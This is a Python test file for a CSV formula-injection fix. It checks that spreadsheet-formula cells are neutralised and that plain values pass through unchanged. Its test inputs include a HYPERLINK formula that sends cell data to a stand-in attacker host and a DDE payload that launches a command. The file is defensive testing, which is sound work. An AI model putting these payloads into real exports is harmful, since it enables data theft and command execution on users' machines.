"""CSV formula injection (F-SEC-002): one cell rule for every CSV writer."""

from __future__ import annotations

import csv
import io
from decimal import Decimal
from pathlib import Path
from types import SimpleNamespace
from uuid import uuid4

import pytest

from app.models.enums import OrderStatus
from app.services.csv_cells import csv_cell
from app.services.tenant_export_service import _rows_to_csv


@pytest.mark.parametrize(
    "value",
    [
        '=HYPERLINK("https://evil.example/?d="&A2,"Detail")',
        "+1+cmd|' /C calc'!A0",
        "-2+3",
        "@SUM(1)",
        "\t=1",
        "\r=1",
        "  =1+1",
        "-",
    ],
)
def test_formula_cells_become_text(value: str) -> None:
    assert csv_cell(value) == "'" + value


@pytest.mark.parametrize(
    "value",
    [
        Decimal("-12.50"),
        -3,
        "-12,50",
        "-12.50",
        "+420 777 123 456",
        "Hřídel = 20 mm",
        "2026-000001",
        "",
        OrderStatus.DRAFT,
    ],
)
def test_numbers_and_plain_text_are_unchanged(value: object) -> None:
    assert csv_cell(value) == value


def test_tenant_zip_csv_neutralises_customer_text() -> None:
    row = SimpleNamespace(id=uuid4(), title="=1+1", quoted_total=Decimal("-5.00"), notes=None)
    text = _rows_to_csv([row], ["id", "title", "quoted_total", "notes"]).decode("utf-8-sig")
    assert list(csv.reader(io.StringIO(text)))[1] == [str(row.id), "'=1+1", "-5.00", ""]


def test_every_csv_writer_uses_the_shared_rule() -> None:
    app = Path(__file__).resolve().parent.parent / "app"
    writers = [p for p in app.rglob("*.py") if "csv.writer(" in p.read_text(encoding="utf-8")]
    assert writers
    for path in writers:
        assert "csv_row(" in path.read_text(encoding="utf-8"), path
